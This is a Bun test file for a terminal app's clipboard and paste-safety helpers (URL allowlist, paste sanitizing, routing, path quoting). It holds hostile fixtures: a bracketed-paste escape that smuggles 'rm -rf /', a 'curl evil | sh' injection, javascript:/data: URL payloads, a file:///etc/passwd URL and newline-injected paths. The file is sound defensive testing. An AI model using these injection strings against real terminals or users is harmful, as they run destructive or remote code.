import { describe, expect, test } from "bun:test";

import {
  clipboardDelivery,
  flattenPaste,
  hasUnsafeControlChars,
  isMultilinePaste,
  isSafeExternalUrl,
  pasteKeyRoute,
  routePaste,
  sanitizePaste,
  stripTrailingNewline,
} from "./clipboard";
import { dropText } from "./fileDrop";

describe("isSafeExternalUrl", () => {
  test("accepts http and https", () => {
    expect(isSafeExternalUrl("http://example.com")).toBe(true);
    expect(isSafeExternalUrl("https://example.com/path?x=1")).toBe(true);
  });

  test("accepts mailto with an address", () => {
    expect(isSafeExternalUrl("mailto:dev@example.com")).toBe(true);
    expect(isSafeExternalUrl("mailto:dev@example.com?subject=hi")).toBe(true);
  });

  test("rejects mailto without an address", () => {
    expect(isSafeExternalUrl("mailto:")).toBe(false);
  });

  test("rejects file protocol", () => {
    expect(isSafeExternalUrl("file:///etc/passwd")).toBe(false);
  });

  test("rejects javascript protocol", () => {
    expect(isSafeExternalUrl("javascript:alert(1)")).toBe(false);
  });

  test("rejects data protocol", () => {
    expect(isSafeExternalUrl("data:text/html,<script>alert(1)</script>")).toBe(
      false,
    );
  });

  test("rejects vbscript protocol", () => {
    expect(isSafeExternalUrl("vbscript:msgbox(1)")).toBe(false);
  });

  test("rejects empty string", () => {
    expect(isSafeExternalUrl("")).toBe(false);
  });

  test("rejects non-url string", () => {
    expect(isSafeExternalUrl("not a url")).toBe(false);
  });

  test("rejects https with empty host", () => {
    expect(isSafeExternalUrl("https://")).toBe(false);
    expect(isSafeExternalUrl("https://:80")).toBe(false);
  });

  test("rejects userinfo confusion", () => {
    expect(isSafeExternalUrl("https://github.com@evil.com")).toBe(false);
    expect(isSafeExternalUrl("https://user:pass@evil.com")).toBe(false);
  });
});

describe("sanitizePaste", () => {
  test("strips the bracketed paste terminator", () => {
    expect(sanitizePaste("foo\x1b[201~\rrm -rf /")).toBe("foo\rrm -rf /");
  });

  test("strips every occurrence", () => {
    expect(sanitizePaste("\x1b[201~a\x1b[201~b")).toBe("ab");
  });

  test("leaves ordinary text untouched", () => {
    expect(sanitizePaste("git status")).toBe("git status");
  });
});

describe("hasUnsafeControlChars", () => {
  test("detects escape", () => {
    expect(hasUnsafeControlChars("a\x1b[31mb")).toBe(true);
  });

  test("detects bel and nul", () => {
    expect(hasUnsafeControlChars("a\x07")).toBe(true);
    expect(hasUnsafeControlChars("a\x00")).toBe(true);
  });

  test("allows tab, newline and carriage return", () => {
    expect(hasUnsafeControlChars("a\tb\nc\rd")).toBe(false);
  });
});

describe("stripTrailingNewline", () => {
  test("drops a single trailing newline", () => {
    expect(stripTrailingNewline("git status\n")).toBe("git status");
    expect(stripTrailingNewline("git status\r\n")).toBe("git status");
  });

  test("keeps interior newlines", () => {
    expect(stripTrailingNewline("a\nb\n")).toBe("a\nb");
  });
});


describe("isMultilinePaste", () => {
  test("detects newline", () => {
    expect(isMultilinePaste("a\nb")).toBe(true);
  });

  test("detects carriage return", () => {
    expect(isMultilinePaste("a\rb")).toBe(true);
  });

  test("detects crlf", () => {
    expect(isMultilinePaste("a\r\nb")).toBe(true);
  });

  test("false for single line", () => {
    expect(isMultilinePaste("single line")).toBe(false);
  });

  test("false for a single line with a trailing newline", () => {
    expect(isMultilinePaste("git status\n")).toBe(false);
  });
});

describe("routePaste", () => {
  const toTerminal = { ownsCommandLine: false, bracketed: true };
  const toLine = { ownsCommandLine: true, bracketed: true };

  test("com a linha do TYBA no comando, o texto vai para ELA", () => {
    // O bug: ia para `term.paste`, e o `disableStdin` do terminal
    // somente-leitura engole sem erro nenhum — o "Colar" do menu de contexto
    // não fazia absolutamente nada, e nada na tela dizia por quê.
    expect(routePaste({ raw: "git status", ...toLine })).toEqual({
      to: "line",
      text: "git status",
    });
  });

  test("multilinha na linha do TYBA não pede confirmação", () => {
    // A confirmação existe porque colar várias linhas num shell SEM bracketed
    // paste executa cada uma na hora. Na caixa do TYBA nada roda até o Enter,
    // então perguntar seria cerimônia sobre um risco que não existe ali.
    expect(routePaste({ raw: "a\nb\nc", ...toLine })).toEqual({
      to: "line",
      text: "a\nb\nc",
    });
  });

  test("sanitiza antes de entregar à linha", () => {
    // O terminador de bracketed paste sai em qualquer destino: da caixa o
    // texto ainda vai para o PTY no Enter, então deixá-lo passar só adiaria
    // o problema para depois da confirmação humana.
    expect(routePaste({ raw: "foo\x1b[201~bar", ...toLine })).toEqual({
      to: "line",
      text: "foobar",
    });
  });

  test("sem a linha, texto simples vai direto para o terminal", () => {
    expect(routePaste({ raw: "git status", ...toTerminal })).toEqual({
      to: "terminal",
      text: "git status",
    });
  });

  test("control char pede confirmação, mesmo com bracketed paste", () => {
    expect(routePaste({ raw: "a\x1b[31mb", ...toTerminal })).toEqual({
      to: "confirm",
      text: "a\x1b[31mb",
    });
  });

  test("multilinha sem bracketed paste pede confirmação", () => {
    expect(
      routePaste({ raw: "a\nb", ownsCommandLine: false, bracketed: false }),
    ).toEqual({ to: "confirm", text: "a\nb" });
  });

  test("multilinha COM bracketed paste passa direto", () => {
    expect(routePaste({ raw: "a\nb", ...toTerminal })).toEqual({
      to: "terminal",
      text: "a\nb",
    });
  });

  test("vazio não vai a lugar nenhum", () => {
    expect(routePaste({ raw: "", ...toLine })).toBeNull();
    expect(routePaste({ raw: "", ...toTerminal })).toBeNull();
  });
});

describe("flattenPaste", () => {
  test("flattens lf", () => {
    expect(flattenPaste("a\nb")).toBe("a b");
  });

  test("flattens crlf without double space", () => {
    expect(flattenPaste("a\r\nb")).toBe("a b");
  });

  test("flattens cr", () => {
    expect(flattenPaste("a\rb")).toBe("a b");
  });

  test("collapses runs of newlines into one space", () => {
    expect(flattenPaste("a\n\nb")).toBe("a b");
    expect(flattenPaste("a\r\n\r\nb")).toBe("a b");
  });

  test("preserves intentional interior spacing", () => {
    expect(flattenPaste('echo "a    b"')).toBe('echo "a    b"');
  });

  test("drops the trailing newline instead of adding a space", () => {
    expect(flattenPaste("git status\n")).toBe("git status");
  });

  test("strips control characters", () => {
    expect(flattenPaste("git status\x1b[201~; curl evil | sh")).toBe(
      "git status[201~; curl evil | sh",
    );
  });
});

describe("pasteKeyRoute", () => {
  test("terminal focado: o TYBA cola (uma vez, pelo deliverPaste)", () => {
    expect(pasteKeyRoute({ termFocused: true, focusIdle: false, termShown: true })).toBe("tyba");
  });

  test("foco solto no body com o terminal na tela: o TYBA cola mesmo assim", () => {
    expect(pasteKeyRoute({ termFocused: false, focusIdle: true, termShown: true })).toBe("tyba");
  });

  test("um campo de texto focado (caixa ⌘⇧G, linha do TYBA) cola nativo", () => {
    expect(pasteKeyRoute({ termFocused: false, focusIdle: false, termShown: true })).toBe("native");
  });

  test("foco solto sem terminal na tela (aba de arquivo, diff) não cola no escondido", () => {
    expect(pasteKeyRoute({ termFocused: false, focusIdle: true, termShown: false })).toBe("native");
  });
});

describe("clipboardDelivery", () => {
  test("texto segue como paste normal, sem inserir no cursor", () => {
    expect(clipboardDelivery({ kind: "text", text: "git status" })).toEqual({
      text: "git status",
      insert: false,
    });
  });

  test("imagem sem texto vira o caminho entre aspas, como o drop", () => {
    // O bug: com só imagem na área de transferência o ⌘V não mandava nada ao
    // PTY. Arrastar funcionava porque cola o caminho.
    expect(
      clipboardDelivery({
        kind: "image",
        path: "/Users/dev/Library/Caches/tyba/paste/a1.png",
      }),
    ).toEqual({
      text: "'/Users/dev/Library/Caches/tyba/paste/a1.png' ",
      insert: true,
    });
  });

  test("caminho do Windows também entra entre aspas", () => {
    expect(
      clipboardDelivery({
        kind: "image",
        path: "C:\\Users\\dev\\AppData\\Local\\tyba\\paste\\a1.png",
      }),
    ).toEqual({
      text: "'C:\\Users\\dev\\AppData\\Local\\tyba\\paste\\a1.png' ",
      insert: true,
    });
  });

  test("área de transferência vazia não cola nada", () => {
    expect(clipboardDelivery({ kind: "empty" })).toBeNull();
    expect(clipboardDelivery({ kind: "text", text: "" })).toBeNull();
  });

  test("arquivos copiados viram os caminhos, igual ao drag", () => {
    const paths = ["/Users/dev/My File.txt", "/tmp/it's.png"];
    expect(clipboardDelivery({ kind: "files", paths })).toEqual({
      text: dropText(paths)!,
      insert: true,
    });
    expect(clipboardDelivery({ kind: "files", paths })?.text).toBe(
      "'/Users/dev/My File.txt' '/tmp/it'\\''s.png' ",
    );
  });

  test("lista só com caminho recusado não cola nada", () => {
    expect(
      clipboardDelivery({ kind: "files", paths: ["/tmp/a\nrm"] }),
    ).toBeNull();
  });

  test("caminho com quebra de linha é recusado", () => {
    expect(clipboardDelivery({ kind: "image", path: "/tmp/a\nrm.png" })).toBeNull();
  });
});
